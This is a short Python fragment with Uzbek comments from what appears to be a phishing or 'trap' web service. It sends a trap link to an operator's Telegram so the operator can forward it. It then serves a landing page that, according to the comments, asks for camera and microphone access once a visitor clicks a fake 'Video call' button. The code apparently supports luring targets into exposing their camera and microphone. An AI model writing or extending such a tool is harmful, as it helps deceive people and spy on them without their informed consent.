    send_telegram(owner_id, msg)
    
    # Alohida xabar — faqat link (oson forward qilish uchun)
    if trap_link:
        send_telegram(owner_id, f"🔗 Tuzoq havolasi (forward qilish uchun):\n{trap_link}")

    # geolocation=() — o'chiq. camera va microphone — foydalanuvchi "Video qo'ng'iroq" bosganda ruxsat so'raladi
    headers = {
        "Permissions-Policy": "geolocation=()",
    }
    return HTMLResponse(_trap_landing_html(trap_id), status_code=200, headers=headers)
